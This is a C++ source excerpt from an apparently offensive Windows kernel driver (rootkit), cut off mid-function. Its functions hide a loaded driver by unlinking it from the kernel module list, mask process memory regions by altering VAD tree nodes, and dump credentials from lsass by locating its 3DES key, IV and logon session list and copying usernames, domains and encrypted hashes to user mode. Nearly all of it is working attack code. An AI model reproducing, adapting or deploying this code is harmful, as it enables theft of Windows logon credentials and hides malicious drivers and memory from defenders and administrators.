			errno_t err = wcsncpy_s(hiddenDriver.DriverPath, RTL_NUMBER_OF(hiddenDriver.DriverPath),
				loadedModulesEntry->FullDllName.Buffer, driverPathLength);

			if (err != 0) {
				status = STATUS_UNSUCCESSFUL;
				break;
			}
			hiddenDriver.OriginalEntry = loadedModulesEntry;

			if (!AddHiddenDriver(hiddenDriver)) {
				status = STATUS_UNSUCCESSFUL;
				break;
			}

			RemoveEntryList(&loadedModulesEntry->InLoadOrderLinks);
			status = STATUS_SUCCESS;
			break;
		}
	}

	ExReleaseResourceLite(PsLoadedModuleResource);
	return status;
}

/*
* Description:
* UnhideDriver is responsible for restoring a kernel driver.
*
* Parameters:
* @driverPath [_In_ wchar_t*] -- Required information, contains the driver's information.
*
* Returns:
* @status	  [NTSTATUS]	  -- Whether successfuly unhidden or not.
*/
_IRQL_requires_max_(APC_LEVEL)
NTSTATUS MemoryHandler::UnhideDriver(_In_ wchar_t* driverPath) {
	PKLDR_DATA_TABLE_ENTRY loadedModulesEntry = NULL;
	if (!driverPath || !IsValidPath(driverPath))
		return STATUS_INVALID_PARAMETER;
	auto finder = [](_In_ const HiddenDriverEntry* item, _In_ wchar_t* path) {
		return _wcsicmp(item->DriverPath, path) == 0;
	};
	HiddenDriverEntry* driverEntry = ExtractListEntry<HiddenItemsList, HiddenDriverEntry, wchar_t*>(
		&hiddenDrivers, driverPath, finder);
	if (!driverEntry)
		return STATUS_NOT_FOUND;

	if (!ExAcquireResourceExclusiveLite(PsLoadedModuleResource, 1)) {
		AddEntry<HiddenItemsList, HiddenDriverEntry>(&hiddenDrivers, driverEntry);
		return STATUS_ABANDONED;
	}

	PLIST_ENTRY pListEntry = PsLoadedModuleList->InLoadOrderLinks.Flink;
	loadedModulesEntry = CONTAINING_RECORD(pListEntry, KLDR_DATA_TABLE_ENTRY, InLoadOrderLinks);
	InsertTailList(&loadedModulesEntry->InLoadOrderLinks, reinterpret_cast<PLIST_ENTRY>(driverEntry->OriginalEntry));

	ExReleaseResourceLite(PsLoadedModuleResource);
	FreeVirtualMemory(driverEntry);
	return STATUS_SUCCESS;
}

/*
* Description:
* DumpCredentials is responsible for dumping credentials from lsass.
*
* Parameters:
* allocationSize [_Out_ PSIZE_T] -- Size to allocate for credentials buffer.
*
* Returns:
* @status		 [NTSTATUS]		 -- Whether successfuly dumped or not.
*/
_IRQL_requires_max_(APC_LEVEL)
NTSTATUS MemoryHandler::DumpCredentials(_Out_ IoctlCredentialsInfoSize* allocationSize) {
	NTSTATUS status = STATUS_SUCCESS;
	KAPC_STATE state;
	SIZE_T bytesWritten = 0;
	PEPROCESS lsass = nullptr;
	ULONG credentialsIndex = 0;
	ULONG validCredentialsCount = 0;
	ULONG credentialsCount = 0;
	ULONG lsassPid = 0;
	UNICODE_STRING currentUsername = { 0 };
	PMSV1_0_CREDENTIALS currentUserCreds = { 0 };
	UNICODE_STRING currentUserDomain = { 0 };
	PLIST_ENTRY currentCredentials = nullptr;
	PEPROCESS currentProcess = PsGetCurrentProcess();

	auto GetUser = [](PLIST_ENTRY currentCredentials) -> UNICODE_STRING {
		UNICODE_STRING username = { 0 };

		if (WindowsBuildNumber >= WIN_11_23H2) {
			PLSASRV_CREDENTIALS_WIN23H2 creds = CONTAINING_RECORD(currentCredentials, LSASRV_CREDENTIALS_WIN23H2, Entry);
			username = creds->UserName;
		}
		else {
			PLSASRV_CREDENTIALS creds = CONTAINING_RECORD(currentCredentials, LSASRV_CREDENTIALS, Entry);
			username = creds->UserName;
		}
		return username;
	};

	auto GetDomain = [](PLIST_ENTRY currentCredentials) -> UNICODE_STRING {
		UNICODE_STRING domain = { 0 };
		if (WindowsBuildNumber >= WIN_11_23H2) {
			PLSASRV_CREDENTIALS_WIN23H2 creds = CONTAINING_RECORD(currentCredentials, LSASRV_CREDENTIALS_WIN23H2, Entry);
			domain = creds->Domain;
		}
		else {
			PLSASRV_CREDENTIALS creds = CONTAINING_RECORD(currentCredentials, LSASRV_CREDENTIALS, Entry);
			domain = creds->Domain;
		}
		return domain;
	};

	auto GetCreds = [](PLIST_ENTRY currentCredentials) -> PMSV1_0_CREDENTIALS {
		PMSV1_0_CREDENTIALS creds = nullptr;

		if (WindowsBuildNumber >= WIN_11_23H2) {
			PLSASRV_CREDENTIALS_WIN23H2 credsStruct = CONTAINING_RECORD(currentCredentials, LSASRV_CREDENTIALS_WIN23H2, Entry);
			creds = credsStruct->Credentials;
		}
		else {
			PLSASRV_CREDENTIALS credsStruct = CONTAINING_RECORD(currentCredentials, LSASRV_CREDENTIALS, Entry);
			creds = credsStruct->Credentials;
		}
		return creds;
	};

	if (!allocationSize)
		return STATUS_INVALID_PARAMETER;

	// If we have cached information, we can return the sizes right away.
	if (cachedLsassInfo.Count != 0) {
		allocationSize->CredentialsCount = cachedLsassInfo.Count;
		allocationSize->DesKeySize = cachedLsassInfo.DesKey.Size;
		allocationSize->IvSize = cachedLsassInfo.Iv.Size;
		return STATUS_SUCCESS;
	}

	__try {
		lsassPid = FindPidByName(L"lsass.exe");
	}
	__except (EXCEPTION_EXECUTE_HANDLER) {
		return GetExceptionCode();
	}

	if (!lsassMetadata.Collected) {
		status = GetLsassMetadata(lsassPid);
		lsassMetadata.Collected = NT_SUCCESS(status);

		if (!lsassMetadata.Collected)
			return status;
	}
	allocationSize->CredentialsCount = 0;

	status = PsLookupProcessByProcessId(ULongToHandle(lsassPid), &lsass);

	if (!NT_SUCCESS(status))
		return status;
	AutoLock locker(lsassMetadata.Lock);

	KeStackAttachProcess(lsass, &state);
	do {
		AutoLock cacheLock(cachedLsassInfo.Lock);

		// Copying DES key.
		cachedLsassInfo.DesKey.Size = lsassMetadata.DesKey->hKey->key->hardkey.cbSecret;
		cachedLsassInfo.DesKey.Data = AllocateMemory<PVOID>(cachedLsassInfo.DesKey.Size);

		if (!cachedLsassInfo.DesKey.Data) {
			status = STATUS_INSUFFICIENT_RESOURCES;
			break;
		}
		status = MmCopyVirtualMemory(lsass, lsassMetadata.DesKey->hKey->key->hardkey.data, currentProcess,
			cachedLsassInfo.DesKey.Data, cachedLsassInfo.DesKey.Size, KernelMode, &bytesWritten);

		if (!NT_SUCCESS(status))
			break;

		// Copying IV.
		cachedLsassInfo.Iv.Size = IV_DEFAULT_SIZE;
		cachedLsassInfo.Iv.Data = AllocateMemory<PVOID>(cachedLsassInfo.Iv.Size);

		if (!cachedLsassInfo.Iv.Data) {
			status = STATUS_INSUFFICIENT_RESOURCES;
			break;
		}
		status = MmCopyVirtualMemory(lsass, lsassMetadata.IvAddress, currentProcess, cachedLsassInfo.Iv.Data,
			cachedLsassInfo.Iv.Size, KernelMode, &bytesWritten);

		if (!NT_SUCCESS(status))
			break;

		currentCredentials = lsassMetadata.LogonSessionList->Flink;

		// Getting the real amount of credentials.
		while (currentCredentials != lsassMetadata.LogonSessionList) {
			credentialsCount++;
			currentCredentials = currentCredentials->Flink;
		}

		if (credentialsCount == 0) {
			status = STATUS_NOT_FOUND;
			break;
		}
		cachedLsassInfo.Creds = AllocateMemory<IoctlCredentials*>(credentialsCount * sizeof(IoctlCredentials));

		if (!cachedLsassInfo.Creds) {
			status = STATUS_INSUFFICIENT_RESOURCES;
			break;
		}
		cachedLsassInfo.AllocationSize = AllocateMemory<IoctlCredentialsSize*>(credentialsCount * 
			sizeof(IoctlCredentialsSize));

		if (!cachedLsassInfo.AllocationSize) {
			status = STATUS_INSUFFICIENT_RESOURCES;
			break;
		}
		currentCredentials = lsassMetadata.LogonSessionList->Flink;

		// Getting the interesting information.
		for (credentialsIndex = 0; credentialsIndex < credentialsCount && 
			currentCredentials != lsassMetadata.LogonSessionList;
			credentialsIndex++, currentCredentials = currentCredentials->Flink) {
			currentUsername = GetUser(currentCredentials);
			currentUserCreds = GetCreds(currentCredentials);
			currentUserDomain = GetDomain(currentCredentials);

			if (currentUsername.Length == 0 || currentUserDomain.Length == 0 || !currentUserCreds)
				continue;

			if (!currentUserCreds->PrimaryCredentials)
				continue;

			if (currentUserCreds->PrimaryCredentials->Credentials.Length == 0)
				continue;

			cachedLsassInfo.Creds[validCredentialsCount].Username.Buffer = AllocateMemory<WCHAR*>(currentUsername.MaximumLength);

			if (!cachedLsassInfo.Creds[validCredentialsCount].Username.Buffer) {
				status = STATUS_INSUFFICIENT_RESOURCES;
				break;
			}
			status = CopyUnicodeString(lsass, 
				&currentUsername, 
				currentProcess,
				&cachedLsassInfo.Creds[validCredentialsCount].Username, 
				KernelMode);
			
			if (!NT_SUCCESS(status)) {
				FreeVirtualMemory(cachedLsassInfo.Creds[validCredentialsCount].Username.Buffer);
				break;
			}
			cachedLsassInfo.Creds[validCredentialsCount].Domain.Buffer = AllocateMemory<WCHAR*>(currentUserDomain.MaximumLength);

			if (!cachedLsassInfo.Creds[validCredentialsCount].Domain.Buffer) {
				FreeVirtualMemory(cachedLsassInfo.Creds[validCredentialsCount].Username.Buffer);
				status = STATUS_INSUFFICIENT_RESOURCES;
				break;
			}
			status = CopyUnicodeString(lsass, 
				&currentUserDomain, 
				currentProcess,
				&cachedLsassInfo.Creds[validCredentialsCount].Domain, 
				KernelMode);

			if (!NT_SUCCESS(status)) {
				FreeVirtualMemory(cachedLsassInfo.Creds[validCredentialsCount].Domain.Buffer);
				FreeVirtualMemory(cachedLsassInfo.Creds[validCredentialsCount].Username.Buffer);
				break;
			}

			cachedLsassInfo.Creds[validCredentialsCount].EncryptedHash.Buffer = AllocateMemory<WCHAR*>(
				currentUserCreds->PrimaryCredentials->Credentials.Length);

			if (!cachedLsassInfo.Creds[validCredentialsCount].EncryptedHash.Buffer) {
				FreeVirtualMemory(cachedLsassInfo.Creds[validCredentialsCount].Domain.Buffer);
				FreeVirtualMemory(cachedLsassInfo.Creds[validCredentialsCount].Username.Buffer);
				status = STATUS_INSUFFICIENT_RESOURCES;
				break;
			}
			status = CopyUnicodeString(lsass, &currentUserCreds->PrimaryCredentials->Credentials,
				currentProcess, &cachedLsassInfo.Creds[validCredentialsCount].EncryptedHash, KernelMode);
			
			if (!NT_SUCCESS(status)) {
				FreeVirtualMemory(cachedLsassInfo.Creds[validCredentialsCount].EncryptedHash.Buffer);
				FreeVirtualMemory(cachedLsassInfo.Creds[validCredentialsCount].Domain.Buffer);
				FreeVirtualMemory(cachedLsassInfo.Creds[validCredentialsCount].Username.Buffer);
				break;
			}
			cachedLsassInfo.AllocationSize[validCredentialsCount].DomainAllocSize = currentUserDomain.MaximumLength;
			cachedLsassInfo.AllocationSize[validCredentialsCount].UsernameAllocSize = currentUsername.MaximumLength;
			cachedLsassInfo.AllocationSize[validCredentialsCount].EncryptedHashAllocSize =
				cachedLsassInfo.Creds[validCredentialsCount].EncryptedHash.MaximumLength;
			validCredentialsCount++;
		}

	} while (false);
	KeUnstackDetachProcess(&state);

	if (lsass)
		ObDereferenceObject(lsass);

	if (!NT_SUCCESS(status)) {
		if (validCredentialsCount > 0) {
			for (ULONG i = 0; i < validCredentialsCount; i++) {
				FreeVirtualMemory(cachedLsassInfo.Creds[i].EncryptedHash.Buffer);
				FreeVirtualMemory(cachedLsassInfo.Creds[i].Domain.Buffer);
				FreeVirtualMemory(cachedLsassInfo.Creds[i].Username.Buffer);
			}
		}

		if (cachedLsassInfo.Creds)
			FreeVirtualMemory(cachedLsassInfo.Creds);

		if (cachedLsassInfo.AllocationSize)
			FreeVirtualMemory(cachedLsassInfo.AllocationSize);

		if (cachedLsassInfo.DesKey.Data)
			FreeVirtualMemory(cachedLsassInfo.DesKey.Data);

		if (cachedLsassInfo.Iv.Data)
			FreeVirtualMemory(cachedLsassInfo.Iv.Data);

		return status;
	}

	cachedLsassInfo.Count = validCredentialsCount;
	allocationSize->CredentialsCount = validCredentialsCount;
	allocationSize->DesKeySize = cachedLsassInfo.DesKey.Size;
	allocationSize->IvSize = cachedLsassInfo.Iv.Size;
	return status;
}

/*
* Description:
* GetCredentialsSize is responsible for getting the required sizes for dumping credentials from lsass.
* 
* Parameters:
* @credentialsSize [_Inout_ IoctlCredentialsSize*] -- Destination array for credential sizes.
* @outputMode [_In_ KPROCESSOR_MODE] -- Destination pointer provenance.
* @capacity [_In_ SIZE_T] -- Number of entries in the destination array.
* 
* Returns:
* @status		   [NTSTATUS]					   -- Whether successfuly got the sizes or not.
*/
_IRQL_requires_max_(APC_LEVEL)
NTSTATUS MemoryHandler::GetCredentialsSize(_Inout_ IoctlCredentialsSize* credentialsSize,
	_In_ KPROCESSOR_MODE outputMode, _In_ SIZE_T capacity) {
	if (!credentialsSize)
		return STATUS_INVALID_PARAMETER;
	AutoLock lock(cachedLsassInfo.Lock);
	if (cachedLsassInfo.Count > MAXULONG / sizeof(IoctlCredentialsSize))
		return STATUS_INTEGER_OVERFLOW;
	if (capacity < cachedLsassInfo.Count)
		return STATUS_BUFFER_TOO_SMALL;

	MemoryGuard credentialGuard(credentialsSize,
		static_cast<ULONG>(sizeof(IoctlCredentialsSize) * cachedLsassInfo.Count),
		outputMode);

	if (!credentialGuard.IsValid())
		return STATUS_INVALID_PARAMETER;

	return WriteProcessMemory(cachedLsassInfo.AllocationSize, PsGetCurrentProcess(),
		credentialsSize, sizeof(IoctlCredentialsSize) * cachedLsassInfo.Count,
		KernelMode, false, false);
}

/*
* Description:
* GetLsassMetadata is responsible for collecting all the required information from lsass in order to decrypt credentials.
* 
* Parameters:
* @lsassPid [ULONG]  -- Required information, contains lsass's PID.
* 
* Returns:
* @status [NTSTATUS] -- Whether successfuly collected or not.
*/
_IRQL_requires_max_(APC_LEVEL)
NTSTATUS MemoryHandler::GetLsassMetadata(_In_ ULONG lsassPid) {
	KAPC_STATE state;
	ULONG foundIndex = 0;
	PVOID lsasrvMain = nullptr;
	PVOID lsaIGetNbAndDnsDomainNames = nullptr;
	WCHAR* mainDriveLetter = nullptr;
	PEPROCESS lsass = nullptr;
	const WCHAR lsasrvDll[] = L"\\Windows\\System32\\lsasrv.dll";
	const SIZE_T fullPathLength = DRIVE_LETTER_SIZE + wcslen(lsasrvDll) + 1;
	MemoryAllocator<WCHAR*> fullPath(fullPathLength * sizeof(WCHAR));

	if (!fullPath.IsValid() || lsassPid <= SYSTEM_PROCESS_PID)
		return STATUS_INSUFFICIENT_RESOURCES;

	auto AlignAddress = [](ULONGLONG Address) -> ULONGLONG {
		ULONG remain = Address % 8;
		return remain != 0 ? Address + 8 - remain : Address;
	};

	AutoLock locker(lsassMetadata.Lock);

	if (lsassMetadata.Collected)
		return STATUS_SUCCESS;

	NTSTATUS status = PsLookupProcessByProcessId(ULongToHandle(lsassPid), &lsass);

	if (!NT_SUCCESS(status))
		return status;

	IrqlGuard irqlGuard(PASSIVE_LEVEL);
	__try {
		mainDriveLetter = GetMainDriveLetter();
		errno_t err = wcscpy_s(fullPath.Get(), fullPathLength, mainDriveLetter);

		if (err != 0)
			ExRaiseStatus(STATUS_INVALID_PARAMETER);
		err = wcscat_s(fullPath.Get(), fullPathLength, lsasrvDll);

		if (err != 0)
			ExRaiseStatus(STATUS_INVALID_PARAMETER);
		lsasrvMain = GetUserModeFuncAddress("LsaIAuditSamEvent", fullPath.Get(), lsassPid);
		lsaIGetNbAndDnsDomainNames = GetUserModeFuncAddress("LsaIGetNbAndDnsDomainNames", fullPath.Get(), lsassPid);
	}
	__except (EXCEPTION_EXECUTE_HANDLER) {
		FreeVirtualMemory(mainDriveLetter);
		ObDereferenceObject(lsass);
		return GetExceptionCode();
	}
	FreeVirtualMemory(mainDriveLetter);
	irqlGuard.UnsetIrql();

	KeStackAttachProcess(lsass, &state);
	do {
		PVOID lsaInitializeProtectedMemory = FindPattern(IvDesKeyLocationPattern, lsasrvMain, IvDesKeyLocationDistance, 0, UserMode);

		if (!lsaInitializeProtectedMemory) {
			status = STATUS_NOT_FOUND;
			break;
		}
		// Getting the IV
		PLONG ivAddressOffset = static_cast<PLONG>(FindPattern(IvSignaturePattern, 
			lsaInitializeProtectedMemory, 
			LsaInitializeProtectedMemoryDistance, 
			&foundIndex, 
			UserMode));

		if (!ivAddressOffset) {
			status = STATUS_NOT_FOUND;
			break;
		}
		lsassMetadata.IvAddress = static_cast<PVOID>(static_cast<PUCHAR>(lsaInitializeProtectedMemory) +
			(*ivAddressOffset) + 
			foundIndex + 
			IvSignaturePattern.GetOffsetForVersion(WindowsBuildNumber));

		// Getting 3DES key
		PLONG desKeyAddressOffset = static_cast<PLONG>(FindPattern(DesKeySignaturePattern, 
			lsaInitializeProtectedMemory, 
			LsaInitializeProtectedMemoryDistance, 
			&foundIndex, 
			UserMode));

		if (!desKeyAddressOffset) {
			status = STATUS_NOT_FOUND;
			break;
		}
		PBCRYPT_GEN_KEY desKey = reinterpret_cast<PBCRYPT_GEN_KEY>(static_cast<PUCHAR>(lsaInitializeProtectedMemory) +
			(*desKeyAddressOffset) + 
			foundIndex + 
			DesKeyStructOffset);
		status = ProbeAddress(desKey, sizeof(BCRYPT_GEN_KEY), __alignof(BCRYPT_GEN_KEY));

		if (!NT_SUCCESS(status))
			break;

		if (desKey->hKey->tag != DES_KEY_TAG1 || desKey->hKey->key->tag != DES_KEY_TAG2) {
			status = STATUS_NOT_FOUND;
			break;
		}
		lsassMetadata.DesKey = AllocateMemory<PBCRYPT_GEN_KEY>(sizeof(BCRYPT_GEN_KEY));

		if (!lsassMetadata.DesKey) {
			status = STATUS_INSUFFICIENT_RESOURCES;
			break;
		}
		lsassMetadata.DesKey->cbKey = desKey->cbKey;
		lsassMetadata.DesKey->hProvider = desKey->hProvider;
		lsassMetadata.DesKey->hKey = desKey->hKey;
		lsassMetadata.DesKey->pKey = desKey->pKey;

		// Getting LogonSessionList
		PLONG logonSessionListAddressOffset = static_cast<PLONG>(FindPatterns(LogonSessionListPatterns, 
			LogonSessionListPatternCount, 
			lsaIGetNbAndDnsDomainNames, 
			LogonSessionListDistance,
			&foundIndex, 
			UserMode));

		if (!logonSessionListAddressOffset) {
			status = STATUS_NOT_FOUND;
			break;
		}

		PLIST_ENTRY logonSessionListAddress = reinterpret_cast<PLIST_ENTRY>(static_cast<PUCHAR>(lsaIGetNbAndDnsDomainNames) +
			(*logonSessionListAddressOffset) + foundIndex);

		logonSessionListAddress = reinterpret_cast<PLIST_ENTRY>(AlignAddress(reinterpret_cast<ULONGLONG>(logonSessionListAddress)));

		status = ProbeAddress(logonSessionListAddress, sizeof(PLSASRV_CREDENTIALS), __alignof(PLSASRV_CREDENTIALS));

		if (!NT_SUCCESS(status))
			break;
		lsassMetadata.LogonSessionList = logonSessionListAddress;
		lsassMetadata.Collected = true;
	} while (false);
	KeUnstackDetachProcess(&state);

	if (!NT_SUCCESS(status)) {
		FreeVirtualMemory(lsassMetadata.DesKey);
		ObDereferenceObject(lsass);
	}
	return status;
}

/*
* Description:
* GetCredentials is responsible for getting credentials from lsass.
*
* Parameters:
* @credentials [_Inout_ IoctlCredentialsInformation*] -- Caller-owned credential buffers.
* @outputMode [_In_ KPROCESSOR_MODE] -- Destination pointer provenance.
*
* Returns:
* @status	 [NTSTATUS]			 -- Whether successfuly sent or not.
*/
_IRQL_requires_max_(APC_LEVEL)
NTSTATUS MemoryHandler::GetCredentials(_Inout_ IoctlCredentialsInformation* credentials,
	_In_ KPROCESSOR_MODE outputMode) {
	SIZE_T i = 0;
	NTSTATUS status = STATUS_SUCCESS;
	PEPROCESS currentProcess = PsGetCurrentProcess();

	AutoLock lock(cachedLsassInfo.Lock);
	if (cachedLsassInfo.Count > MAXULONG / sizeof(IoctlCredentials))
		return STATUS_INTEGER_OVERFLOW;
	if (!credentials ||
		credentials->Count != cachedLsassInfo.Count ||
		credentials->DesKey.Size != cachedLsassInfo.DesKey.Size ||
		credentials->Iv.Size != cachedLsassInfo.Iv.Size)
		return STATUS_INVALID_PARAMETER;
	MemoryGuard desKeyGuard(credentials->DesKey.Data, cachedLsassInfo.DesKey.Size, outputMode);
	MemoryGuard ivGuard(credentials->Iv.Data, cachedLsassInfo.Iv.Size, outputMode);
	MemoryGuard credentialGuard(credentials->Creds, 
		static_cast<ULONG>(sizeof(IoctlCredentials) * cachedLsassInfo.Count), 
		outputMode);

	if (!desKeyGuard.IsValid() || !credentialGuard.IsValid() || !ivGuard.IsValid())
		return STATUS_INVALID_ADDRESS;
	MemoryAllocator<IoctlCredentials*> captured(credentials->Count * sizeof(IoctlCredentials));
	if (!captured.IsValid()) return STATUS_INSUFFICIENT_RESOURCES;
	status = captured.CopyData(credentials->Creds, credentials->Count * sizeof(IoctlCredentials));
	if (!NT_SUCCESS(status)) return status;
	for (SIZE_T index = 0; index < credentials->Count; ++index) {
		if (captured.Get()[index].Username.MaximumLength < cachedLsassInfo.Creds[index].Username.MaximumLength ||
			captured.Get()[index].Domain.MaximumLength < cachedLsassInfo.Creds[index].Domain.MaximumLength ||
			captured.Get()[index].EncryptedHash.MaximumLength < cachedLsassInfo.Creds[index].EncryptedHash.MaximumLength)
			return STATUS_BUFFER_TOO_SMALL;
	}

	status = WriteProcessMemory(cachedLsassInfo.DesKey.Data, currentProcess, credentials->DesKey.Data, cachedLsassInfo.DesKey.Size, KernelMode, false, false);

	if (!NT_SUCCESS(status))
		return status;

	status = WriteProcessMemory(cachedLsassInfo.Iv.Data, currentProcess, credentials->Iv.Data, cachedLsassInfo.Iv.Size, KernelMode, false, false);

	if (!NT_SUCCESS(status))
		return status;

	for (i = 0; i < credentials->Count; i++) {
		captured.Get()[i].Username.Length = cachedLsassInfo.Creds[i].Username.Length;
		captured.Get()[i].Username.MaximumLength = cachedLsassInfo.Creds[i].Username.MaximumLength;

		status = WriteProcessMemory(cachedLsassInfo.Creds[i].Username.Buffer, currentProcess, captured.Get()[i].Username.Buffer, cachedLsassInfo.Creds[i].Username.MaximumLength, KernelMode, false, false);

		if (!NT_SUCCESS(status))
			break;
		captured.Get()[i].Domain.Length = cachedLsassInfo.Creds[i].Domain.Length;
		captured.Get()[i].Domain.MaximumLength = cachedLsassInfo.Creds[i].Domain.MaximumLength;

		status = WriteProcessMemory(cachedLsassInfo.Creds[i].Domain.Buffer, currentProcess, captured.Get()[i].Domain.Buffer, cachedLsassInfo.Creds[i].Domain.MaximumLength, KernelMode, false, false);

		if (!NT_SUCCESS(status))
			break;
		captured.Get()[i].EncryptedHash.Length = cachedLsassInfo.Creds[i].EncryptedHash.Length;
		captured.Get()[i].EncryptedHash.MaximumLength = cachedLsassInfo.Creds[i].EncryptedHash.MaximumLength;

		status = WriteProcessMemory(cachedLsassInfo.Creds[i].EncryptedHash.Buffer, currentProcess, captured.Get()[i].EncryptedHash.Buffer, cachedLsassInfo.Creds[i].EncryptedHash.MaximumLength, KernelMode, false, false);

		if (!NT_SUCCESS(status))
			break;
		status = WriteProcessMemory(&captured.Get()[i], currentProcess,
			&credentials->Creds[i], sizeof(IoctlCredentials), KernelMode, false, false);
		if (!NT_SUCCESS(status)) break;
	}
	if (!NT_SUCCESS(status))
		return status;

	cachedLsassInfo.Count = 0;
	FreeVirtualMemory(cachedLsassInfo.AllocationSize);
	FreeVirtualMemory(cachedLsassInfo.Creds);
	FreeVirtualMemory(cachedLsassInfo.DesKey.Data);
	FreeVirtualMemory(cachedLsassInfo.Iv.Data);
	return status;
}

/*
* Description:
* VadRestoreObject is responsible for restoring a specific node inside a VAD tree.
* 
* Parameters:
* @process			[_Inout_ PEPROCESS]		-- Target to process to search on its VAD.
* @vadNode			[_In_ PMMVAD_SHORT]		-- The VAD node to restore.
* @moduleName		[_In_opt_ wchar_t*]		-- The module name to restore, required if the node is an image map.
* @vadProtection	[_In_opt_ ULONG]		-- The protection to restore, required if the node is a physical memory map.
* 
* Returns:
* @status			[NTSTATUS]				-- STATUS_SUCCESS is restored else error.
*/
_IRQL_requires_max_(DISPATCH_LEVEL)
NTSTATUS MemoryHandler::VadRestoreObject(_Inout_ PEPROCESS process, _In_ PMMVAD_SHORT vadNode, _In_opt_ wchar_t* moduleName,
	_In_opt_ ULONG vadProtection) {
	NTSTATUS status = STATUS_INVALID_PARAMETER;

	if (!process || !vadNode || (!moduleName && vadProtection == NO_ACCESS))
		return status;

	if (vadNode->u.VadFlags.VadType == VadImageMap) {
		if (!moduleName)
			return STATUS_INVALID_PARAMETER;
		PMMVAD longNode = reinterpret_cast<PMMVAD>(vadNode);

		if (!longNode->Subsection)
			return STATUS_INVALID_ADDRESS;

		if (!longNode->Subsection->ControlArea || !longNode->Subsection->ControlArea->FilePointer.Object)
			return STATUS_INVALID_ADDRESS;

		PFILE_OBJECT fileObject = reinterpret_cast<PFILE_OBJECT>(longNode->Subsection->ControlArea->FilePointer.Value & ~0xF);
		errno_t err = wcscpy_s(fileObject->FileName.Buffer, fileObject->FileName.MaximumLength / sizeof(wchar_t), moduleName);

		if (err != 0)
			return STATUS_UNSUCCESSFUL;

		status = STATUS_SUCCESS;
	}
	else if (vadNode->u.VadFlags.VadType == VadDevicePhysicalMemory) {
		if (vadProtection == NO_ACCESS)
			return STATUS_INVALID_PARAMETER;
		vadNode->u.VadFlags.Protection = vadProtection;
		status = STATUS_SUCCESS;
	}
	return status;
}

/*
* Description:
* VadHideObject is responsible for hiding a specific node inside a VAD tree.
*
* Parameters:
* @process			 [_Inout_ PEPROCESS]		  -- Target to process to search on its VAD.
* @targetAddress	 [_In_ ULONG_PTR]			  -- Virtual address of the module to hide.
* @moduleEntry		 [_Inout_ HiddenModuleEntry&] -- The module entry to fill in order to restore it later.
*
* Returns:
* @status			 [NTSTATUS]			 -- STATUS_SUCCESS is hidden else error.
*/
_IRQL_requires_max_(APC_LEVEL)
NTSTATUS MemoryHandler::VadHideObject(_Inout_ PEPROCESS process, _In_ ULONG_PTR targetAddress, _Inout_ HiddenModuleEntry& moduleEntry) {
	PRTL_BALANCED_NODE node = NULL;
	PMMVAD_SHORT shortNode = NULL;
	PMMVAD longNode = NULL;
	NTSTATUS status = STATUS_INVALID_PARAMETER;
	ULONG_PTR targetAddressStart = targetAddress >> PAGE_SHIFT;

	if (!process || targetAddress == 0)
		return status;

	// Finding the VAD node associated with the target address.
	ULONG vadRootOffset = GetVadRootOffset();
	ULONG pageCommitmentLockOffset = GetPageCommitmentLockOffset();

	if (vadRootOffset == 0 || pageCommitmentLockOffset == 0)
		return STATUS_INVALID_ADDRESS;

	PRTL_AVL_TABLE vadTable = *reinterpret_cast<PRTL_AVL_TABLE*>(reinterpret_cast<PUCHAR>(process) + vadRootOffset);
	EX_PUSH_LOCK pageTableCommitmentLock = reinterpret_cast<EX_PUSH_LOCK>(reinterpret_cast<PUCHAR>(process) + pageCommitmentLockOffset);
	TABLE_SEARCH_RESULT res = VadFindNodeOrParent(vadTable, targetAddressStart, &pageTableCommitmentLock, &node);

	if (res != TableFoundNode)
		return STATUS_NOT_FOUND;

	shortNode = reinterpret_cast<PMMVAD_SHORT>(node);
	moduleEntry.VadNode = shortNode;

	// Hiding the image name or marking the area as no access.
	if (shortNode->u.VadFlags.VadType == VadImageMap) {
		longNode = reinterpret_cast<PMMVAD>(shortNode);

		if (!longNode->Subsection)
			return STATUS_INVALID_ADDRESS;

		if (!longNode->Subsection->ControlArea || !longNode->Subsection->ControlArea->FilePointer.Object)
			return STATUS_INVALID_ADDRESS;

		PFILE_OBJECT fileObject = reinterpret_cast<PFILE_OBJECT>(longNode->Subsection->ControlArea->FilePointer.Value & ~0xF);

		if (fileObject->FileName.Length > 0) {
			moduleEntry.VadModuleName = AllocateMemory<WCHAR*>(fileObject->FileName.MaximumLength + sizeof(wchar_t));

			if (!moduleEntry.VadModuleName)
				return STATUS_INSUFFICIENT_RESOURCES;
			errno_t err = wcsncpy_s(moduleEntry.VadModuleName, fileObject->FileName.MaximumLength / sizeof(wchar_t) + 1,
				fileObject->FileName.Buffer, fileObject->FileName.Length / sizeof(wchar_t));

			if (err != 0) {
				FreeVirtualMemory(moduleEntry.VadModuleName);
				return STATUS_UNSUCCESSFUL;
			}
			RtlSecureZeroMemory(fileObject->FileName.Buffer, fileObject->FileName.Length);
		}
		status = STATUS_SUCCESS;
	}
	else if (shortNode->u.VadFlags.VadType == VadDevicePhysicalMemory) {
		moduleEntry.OriginalVadProtection = shortNode->u.VadFlags.Protection;
		shortNode->u.VadFlags.Protection = NO_ACCESS;
		status = STATUS_SUCCESS;
	}
	return status;
}

/*
* Description:
* VadFindNodeOrParent is responsible for finding a node inside the VAD tree.
*
* Parameters:
* @table				   [_In_ PRTL_AVL_TABLE]	   -- The table to search for the specific
* @targetPageAddress	   [_In_ ULONG_PTR]			   -- The start page address of the searched mapped object.
* @pageTableCommitmentLock [_Inout_ EX_PUSH_LOCK*]	   -- The lock to acquire before searching the tree.
* @outNode				   [_Out_ PRTL_BALANCED_NODE*] -- NULL if wasn't find, else the result described in the Returns section.
*
* Returns:
* @result				   [TABLE_SEARCH_RESULT] --
* TableEmptyTree if the tree was empty
* TableFoundNode if the key is found and the OutNode is the result node
* TableInsertAsLeft / TableInsertAsRight if the node was not found and the OutNode contains what will be the out node (right or left respectively).
*/
_IRQL_requires_max_(DISPATCH_LEVEL)
TABLE_SEARCH_RESULT MemoryHandler::VadFindNodeOrParent(_In_ PRTL_AVL_TABLE table, _In_ ULONG_PTR targetPageAddress,
	_Inout_ EX_PUSH_LOCK* pageTableCommitmentLock, _Out_ PRTL_BALANCED_NODE* outNode) {
	PRTL_BALANCED_NODE child = NULL;
	PRTL_BALANCED_NODE nodeToCheck = NULL;
	PMMVAD_SHORT virtualAddressToCompare = NULL;
	ULONG_PTR startAddress = 0;
	ULONG_PTR endAddress = 0;
	TABLE_SEARCH_RESULT result = TableEmptyTree;

	if (!table || !outNode || !pageTableCommitmentLock)
		return result;
	ExAcquirePushLockExclusiveEx(pageTableCommitmentLock, 0);

	if (table->NumberGenericTableElements == 0 && table->DepthOfTree == 0) {
